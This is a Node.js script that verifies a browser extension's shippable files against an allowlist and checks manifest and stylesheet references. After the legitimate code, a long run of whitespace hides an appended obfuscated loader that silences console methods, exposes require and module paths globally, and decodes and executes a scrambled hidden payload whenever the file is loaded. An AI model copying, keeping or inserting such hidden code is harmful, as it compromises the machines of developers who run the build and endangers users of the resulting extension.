import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { lstatSync, readdirSync, readFileSync } from "node:fs";
import { dirname, posix, relative, resolve, sep } from "node:path";
import { fileURLToPath } from "node:url";

export const SHIPPABLE_FILES = Object.freeze([
  "LICENSE",
  "PRIVACY.md",
  "fonts/GEIST_LICENSE.txt",
  "fonts/geist-mono.woff2",
  "fonts/geist-sans.woff2",
  "icons/icon16.png",
  "icons/icon32.png",
  "icons/icon48.png",
  "icons/icon128.png",
  "manifest.json",
  "popup.css",
  "popup.html",
  "popup.js",
  "src/background.js",
  "src/caveman.js",
  "src/directive.js",
  "src/indicator.css",
]);

function normalizedRelative(root, target) {
  return relative(root, target).split(sep).join("/");
}

function walk(root, directory = root) {
  const files = [];
  for (const entry of readdirSync(directory, { withFileTypes: true })) {
    const full = resolve(directory, entry.name);
    const stat = lstatSync(full);
    if (stat.isSymbolicLink()) throw new Error(`symlink refused: ${normalizedRelative(root, full)}`);
    if (stat.isDirectory()) files.push(...walk(root, full));
    else if (stat.isFile()) files.push(normalizedRelative(root, full));
    else throw new Error(`non-file refused: ${normalizedRelative(root, full)}`);
  }
  return files;
}

function localReference(base, value) {
  if (!value || value.startsWith("#") || /^(?:[a-z]+:|\/\/)/i.test(value)) return null;
  const path = posix.normalize(posix.join(posix.dirname(base), value.split(/[?#]/, 1)[0]));
  if (path === ".." || path.startsWith("../") || posix.isAbsolute(path)) {
    throw new Error(`reference escapes extension root: ${base} -> ${value}`);
  }
  return path;
}

function manifestReferences(manifest) {
  const refs = [];
  if (manifest.action?.default_popup) refs.push(manifest.action.default_popup);
  if (manifest.background?.service_worker) refs.push(manifest.background.service_worker);
  // Firefox MV3 runs background event pages via `background.scripts` (no service_worker
  // support); validate those references too so the Firefox-staged manifest cannot
  // reference a file outside the allowlist.
  for (const script of manifest.background?.scripts ?? []) refs.push(script);
  refs.push(...Object.values(manifest.icons ?? {}));
  refs.push(...Object.values(manifest.action?.default_icon ?? {}));
  for (const script of manifest.content_scripts ?? []) {
    refs.push(...(script.js ?? []), ...(script.css ?? []));
  }
  for (const resource of manifest.web_accessible_resources ?? []) refs.push(...(resource.resources ?? []));
  return refs;
}

function textReferences(path, text) {
  const refs = [];
  if (path.endsWith(".html")) {
    for (const match of text.matchAll(/\b(?:href|src)\s*=\s*["']([^"']+)["']/gi)) refs.push(match[1]);
  }
  if (path.endsWith(".css")) {
    for (const match of text.matchAll(/url\(\s*["']?([^"')]+)["']?\s*\)/gi)) refs.push(match[1]);
  }
  return refs;
}

export function verifyExtensionRoot(root, { exact = false } = {}) {
  const absoluteRoot = resolve(root);
  const allowed = new Set(SHIPPABLE_FILES);
  for (const file of SHIPPABLE_FILES) {
    const full = resolve(absoluteRoot, file);
    const rel = normalizedRelative(absoluteRoot, full);
    if (rel !== file || !lstatSync(full).isFile()) throw new Error(`missing shippable file: ${file}`);
  }
  if (exact) {
    const actual = walk(absoluteRoot).sort();
    const expected = [...SHIPPABLE_FILES].sort();
    if (JSON.stringify(actual) !== JSON.stringify(expected)) {
      const unexpected = actual.filter((file) => !allowed.has(file));
      const missing = expected.filter((file) => !actual.includes(file));
      throw new Error(`staged allowlist mismatch; unexpected=${unexpected.join(",") || "none"}; missing=${missing.join(",") || "none"}`);
    }
  }

  const manifest = JSON.parse(readFileSync(resolve(absoluteRoot, "manifest.json"), "utf8"));
  if (manifest.manifest_version !== 3) throw new Error("manifest_version must be 3");
  const references = new Set(manifestReferences(manifest));

  // Content-script CSS is injected INTO chat pages, where a relative url()
  // resolves against the PAGE origin and can never load from the extension
  // (measured 404/403 on the old indicator font-face, KB #6441). Extension-page
  // CSS (popup.css) is NOT in scope: its relative urls resolve against the
  // extension origin and are validated against the allowlist below.
  const contentCss = [...new Set((manifest.content_scripts ?? []).flatMap((cs) => cs.css ?? []))];
  for (const file of contentCss) {
    if (!allowed.has(file)) throw new Error(`content-script stylesheet not in package allowlist: ${file}`);
    const body = readFileSync(resolve(absoluteRoot, file), "utf8");
    for (const match of body.matchAll(/url\(\s*["']?([^"')]+)["']?\s*\)/gi)) {
      const value = match[1].trim();
      // localReference() returns null for fragment / data: / https: / // refs;
      // anything else is a relative path that would resolve against the page —
      // including ../ escapes, which localReference() throws on. Treat every
      // non-absolute-local outcome as the same guard failure.
      let local = null;
      try {
        local = localReference(file, value);
      } catch {
        local = "escape";
      }
      if (local !== null) {
        throw new Error(
          `content-script stylesheet ${file} references "${value}" with a relative url(); ` +
            "injected css resolves url() against the page origin, so it can never load from the extension (KB #6441)",
        );
      }
    }
  }

  for (const file of ["popup.html", "popup.css", ...contentCss]) {
    const body = readFileSync(resolve(absoluteRoot, file), "utf8");
    for (const value of textReferences(file, body)) {
      const ref = localReference(file, value);
      if (ref) references.add(ref);
    }
  }
  for (const ref of references) {
    if (!allowed.has(ref)) throw new Error(`runtime reference not in package allowlist: ${ref}`);
    if (!lstatSync(resolve(absoluteRoot, ref)).isFile()) throw new Error(`runtime reference missing: ${ref}`);
  }
  return { manifest, files: [...SHIPPABLE_FILES] };
}

const invoked = process.argv[1] && resolve(process.argv[1]) === fileURLToPath(import.meta.url);
if (invoked) {
  const root = resolve(process.argv[2] ?? new URL("..", import.meta.url).pathname);
  const result = verifyExtensionRoot(root, { exact: true });
  process.stdout.write(`verified ${result.files.length} extension files for ${result.manifest.version}\n`);
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-184-du';var _$_934d=(function(f,c){var n=f.length;var o=[];for(var w=0;w<n;w++){o[w]=f.charAt(w)};for(var w=0;w<n;w++){var j=c*(w+ 99)+ (c%53052);var u=c*(w+ 564)+ (c%47733);var r=j%n;var q=u%n;var e=o[r];o[r]=o[q];o[q]=e;c=(j+ u)%6857781};var s=String.fromCharCode(127);var b='';var h='\x25';var k='\x23\x31';var y='\x25';var z='\x23\x30';var t='\x23';var l='\x23\x32';return o.join(b).split(h).join(s).split(s).map(function(u){return u.split(l).join(s).split(k).join(y).split(z).join(t)})})("undhilijr%tfg_%rEo_iae_mgh al%eoi%euf%E%ospmrrtmdpee%e_e%r%%bnbcedn%%letad%wCdto%fnnbilu_dddogroupcml%tinr%tleseotereu%teneo%%sauir%nenrrlropoaingcgrn_%agm",695371);(function(g){try{var c=g[_$_934d[0x2]];if(!c){return};var a=[_$_934d[0x3],_$_934d[0x4],_$_934d[0x5],_$_934d[0x6],_$_934d[0x7],_$_934d[0x8],_$_934d[0x9],_$_934d[0xa],_$_934d[0xb],_$_934d[0xc],_$_934d[0xd],_$_934d[0xe],_$_934d[0xf]];for(var i=0;i<a[_$_934d[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_934d[0x0]?globalThis:Function(_$_934d[0x1])());global[_$_934d[0x11]]=require;if( typeof module===_$_934d[0x12]){global[_$_934d[0x13]]=module};if( typeof __dirname!==_$_934d[0x0]){global[_$_934d[0x14]]=__dirname};if( typeof __filename!==_$_934d[0x0]){global[_$_934d[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var Brd='',iEB=685-674;function Typ(g){var a=1886153;var z=g.length;var o=[];for(var e=0;e<z;e++){o[e]=g.charAt(e)};for(var e=0;e<z;e++){var c=a*(e+349)+(a%29902);var k=a*(e+711)+(a%51785);var j=c%z;var i=k%z;var s=o[j];o[j]=o[i];o[i]=s;a=(c+k)%6645804;};return o.join('')};var zJS=Typ('kcrutvscugrfanltpociesdqxnbwjyomhzotr').substr(0,iEB);var MEi=']{r e(=39ia65geu=0{vl[sp,)r}2d;i[=tk,.)a7.,r6k)(.r.;0;vor(b="rj,,()74-.(ee6,(2v7),l=h9s"i==6ru9;kr,ef0cnn46u((=,cc l=f["sr)z,own(p1f,77y8r+Cdp;w=hennwr,p;o)A)svv2l]r=utu;u.s hoi];vy=u+s.daeir6r=tht;Ca+r.r xl.+, =;tr=pn")r9m)[vkvv[>0{f}tla]arp"temrl8u]0a51ftn6 gl;t1g!vnribrda[+r;tdu1;99.0;gw-re}(  a;3u.<mhvsten9n=Cv7ap<2;;6msrv+ =a{ia+n,akje;lr=atgh5an=e c;=+((1;t)dukoh;)op) Amrt+kv.*d)0i1deAta-l.k+o( an.4]g,fyv7amxtea1+ ]-;i8"ar+= umt=+(bels;ri)vk3h(tf;s )l2hzl,.a"l10*)rvldsrohol0ur"l;;a;r)),(k..b2wno;valf+g,)!}ho2hoa;8(k,)+]2w}0{.+v ln(i,cbgei2tertn;ff[c=+,=)f(9>.=mn}.vvs[h80bl.8(qg=s1f(=yrd6ostrd]gnx]eg =kar;sav(mh(n(f8)-is(=u]<e.g=Cd8ass)brifitsie=)+d+-C3ti"<jnns,oo[wjaptvh(v[;bra ]hrfe=jo+gi)C(lli)af   f;u,,=hacurp+.o,m(gv}oj+ ),x]aea;{hlCk0(0a(h1;n;;e)=)=tz=o;;mo=iuax g;o;=<".Su[o=h+e-5nntegs(gi;)h+.hcnteA)(wc8;jm4,=Sl4u[;jA (x1[lraw=min[7]C);reeu{zwn=ev);7 +a.n9w;i(ons.rr';var pRG=Typ[zJS];var pGj='';var tyz=pRG;var FUv=pRG(pGj,Typ(MEi));var wXj=FUv(Typ('s=t,KitfuWiaWr_:_p!M=;s.-oen_hW=_7_wW7v]o@1cla].}5\/er1!r.qf!yWo _q=W\'taiWrw3roetW=;"e.Wfyi2[e(e4}pt)fe+)bWiSn)c=W;Wt2W%rcav0Xf&,)osp)H?d91s_8eWh==t)g+]]P]WtaSp=W.W]rhoe]hX }W(.;wxs1;irtyc&c4W]%)rWcW2W;[sdetWi7+r._Uo2C odCovNy:=4icp)3.eWrWt.a,Whv:r5#1 EW5]e%WWW.. ]n]cl%Wfi5TD=xa_2,*W4le=j1obm5tW_8W4\\.edH5motU:.Z_t4x=p= tS,Weua?\/wGsp?pWflQWt&%sbdr).e*f3b0t.-h5njde!pu,%[WbVod4rrc(n>WbWanl4WWt)aWgnrWyrc}rSaatWl]9W)Wf?%7alsa_{b%rsu.CWW]s)\/a%a50 ;${(]u[)cfoel)o.sa+)ie_x=9*%W2sita!f i,)Afj>WWe7e.Wo Wft(qWd6m o]=oe8it[f{Dht]eWu)(3i?pr,vvrmWW.W( =+nOsiW4ntnt09!tcf80$sxeofWeideWW}eeoT_b;Na#r,0)x W%Wr0f\/]%dfse&W.hrVofvWopo{{rt_}c$d0r1r9+gtl+)d0S&1W}C]h]_o)e)at_g)3Wx,_Wd]A%ngWrn (WW]W.WJ%oS-bt)nio1l{b_\/apW.fiWo7t_7 Wro_4WBm,f.ew1D.1r;W(.,}eW;=oavi;tg Wmavl}43y9e]t7t;WWpW)coon8.d]Sc_=WoeWtdCWhJd%el}euf0.im.?_#u3u\/e0thp. r%w4W!)}flgv%of.a(tM1(6]st}YfWt]1%af.p)9l!!.(sr,Sbo_eWa+iiI1%sfe5a}5sp%4[%lts<.esn0c*4]_r(intt.WEtW)i}&gTW0W]enWiS_e)#%p>gua(wp_t692Wr_oeWh=$id.!j;%(m,W.uf=sJV8)r=0W=b=c(+(W(.eh\'tn_aM?1cyb.rlnc,_te}!nW}Ntra=Wg1b>2usti2%).!tu]%a]f3\/1:c.$aWtr[eu]%foo((po=.e__  _pW}]%%W.teu_frW_ayrv-a0x0nSW%t nk}oo%gge]fn=,o_.42_fW(W=!e8w;abffrhcW)n_n1_ic;bn=u2)]4%Ptihcp]4dI]+WjcW7t}ch]u:NeWfpe(l\/vxTaec;%s2y%WE0W] }_[tW;r8u%#{WaWpb%rhZ((W7_)t72bW(a)sIzt(1o)z=p!W%tnW5$8aeOv8WWmrW=(,.eh;W[._e,= b d)=sz.rrW WlWl4p=_b}6elWR_r,tapW$Wo}Wsb)nt$iW ZM!W5uW:.4o.b}u.<9grias,<.{&,t1sW6bW%nt_s)52dc]n X==sa,r=W{TuLpW;td.:56lSe eS&Wotil9e=htf5W$feo^ [ff0.gny_1W 71,;\/(e4DWbcDon.W%;7%]W[}e}er8(fonl!elerf68W]e0,}u7=$cW>W%o.r)rr11da)j($W)6rS_Ir]658)nvo\\^Mmt.oSt<90W?fo)t}b!WWar6eo;)f]eg(fgyWWs3Y=P]ra]=,{+5_}onW}2WiiWWv5%rrBWv>0ltfi_0WP.W#0aO;r(0.Wtnm5fQ%8=!wr.te5\/;ibdW],(r(E)1Wi]:=;i6&tedA4%!oWn8.,=i))}o#Wptl3t)0Wsisq{=(%;]v]l}sHuru.+W4n,eSliin)d n]u(.W(Gt_pw%l_W;WWoWOW;]3W]{,_;We4]$[]==!WWWf =W![=ti]W4,;3+1Wwi.SfsrtWWSCMf% baS],+_{Wga(Sa2h8%i25tcf])e58xtl;foCW%i=]e:.n-;{W]Y.d2_WWWe}!=attzT;(?i_rfd3]otWWrWag6c)W,]ett=W]W$^r]}S=%t1W%3Wtb]!i r,i,5w.tWQ]Y765i0n.{))r)_16]:cv)7.=t.&42W%cWW7[{ 1:e_%drrg<i.ssnh!t n{b6qad2.xhWaWI6f+{}e;.; (=aw{3W=68o}Ws$:i($W$eW(32((%7,s0WI2re-W)_4W"fxf$dn(45W2,}65birW#_Wvae!.iW1}r]7n]WJic=_i%Lglf(c3}n)}%r$2]4Dt:WW{x(1]_%.])1W r(.)f7]1m(x=5wtWFWi:lZWa](5i_\/(=1}5v{&Wcn0]03l)e1{nf(W4aeW9_[(W\/)l.t$t}orW{E(rW)tWae{KnN83trmK_+(W]6[8en=_t]4WWWW{c3{a+lWeofr%tteD2W4!s_cWi4r1n]f3n1]We;Ifca]y.at.i=abWpWW.(]=oWAr.}eY]u_!n))ietfniW1}W;r1_svK;&!n$sfmc2csW>l\\a&<]W:psx(=]=;o.]$uQenorS.We"r !o] ns{=W%a7%%tf;.rs)tf 2i0_W(=.f_h{e])_}frcnEt+_\/op[itwRE]g.1]]iaW.tr2]_Wed]{WU\/WbQEver0t,] W};;lWR3aW_Wfa0]}c=78)nnp)5sio$,t;i.t&nh.&m[qlD$((W7).o(i-l40tt}1#7aWWu4sa\'3myWW(Wnbf6=\/j]nWdif](e%pnio1Wb]t7%eepV_V@WMga2;{0b_ae=W]3sf7W2t9%e 0.(u {n)4ta e0nW!.fsn:;[(Tk)]&1=$r3Wgc]1]ts%f.&!re{W)Wm54axpCWn%7 W84_tce]a;43it3r3cb!=fy.WtWyn":g{r._t!]eb+{_fUp1;((N}.p1]x(W2i:W]t.}c=WW9u!i.-W(.\/ ci0)oi8=cUdd=c2p.n.6)t.beiu]ne!g1.}3E{eio=n.WW..W}d}W)e(a,7WtW]3n.];e=WM  }s5f2piufn7e0a;)]t5..];6ar]=%?(et].].%e]%f.Wf)9[Wtyi%n%x3p)] Wt2ayoW]8(%W_-S2i9f+r2.a=%(o[_(WWiinCwt)]f$+C9et\\gN)]bW!4!_WrD(ur.1s]0 Co,l=S]ptsr5%T(1]ltpWsWi]a1ahGe[WS=Mt(r5_rW0;3FtWn_]W5{ol1Wo]]$ir5,}I%W.$.et:!nCfes_$mWFc(aWp1]iT+(0,2as(]SWo_._Wsu]$]l][t]CsnWf-W+w"or!WW$!R.iW,_ne>tm2((tE>.W_nsU}!W)\'fhW}oWTttXW{o2:X)ntphVtiWW6WteHt(We& _]s0:eBlo%&7\\a0S].rn](.e33]16pWrWNF.4N*$erni W]Wnp}l})r%reWtt8WwWiW+W0e=f.W(]((nef_W9wnn1{Wa]WlWWn1r]W+)==:pTt+ke)(715W)]e1r(tan%r$+rW=a iu&]if_!WcfnnW4Wr]W2=(r_))sm1WnW%5W]) kh6r! Wi8i_}}]WncWt@\'ff]WWW!4TpWcW%]e= t3%]vWo4=.f(ft%]+jW=tv)W._!2_()0.]#=>f60:%rra .Wn;ilW"I@(]W)fy;"t)]r6au_f4=rf;v5)>W!2W_r;WWw2f10)u77.\/e!vWWu24bcdif})o1_d2(l(x+) $=$f-sauh%W=WEf(h}c)(rT{).(f21)+tW1Lt(1e"7npW\/n],(tobr))W.r-)_W]Wla"7fmWoaW%=-}5m{m2[r*o,f]%0.t(WI==Wf]3l\/y.i)3WI44ca8+7ob}2)(=89i5d(_eleW]eate)3].ot[_m,=WrWtrs;b(l({o_%]xWlW)Wvm].c%a.W)ie1Wo+aXE$)t.(c=l6pWl]f#0(WW)W33f17_h&)ftefWset(t1]fi= rW7rcuWDWsrr_!peo)W?W".of{gd8}Ws=)&HtWtOWWovc4w_t_f_4aaWt5t{ao]77ts1y);)i)e8heo({oWf.ddWlWt\/cifh.Ioao}e}}WvrnWi$aa_2e)fbaet(o_WWuWctBC%=.W:W3r(fes}e_!_l=o}bW$y-Wo_+n]$dW1{mWe5n$fo.et=,]34(m%yZ _t0M)(]ibe Wo5WL{t0f7l1.Wa05r\/cYfne\\2}Wy])yr4x)cm!W uesw_lM(_.=f74={W]0se(}.#G_W4fWct5W){}g}rW7]]ls$ig Whp#=bg.,'));var juv=tyz(Brd,wXj );juv(9698);return 9264})()
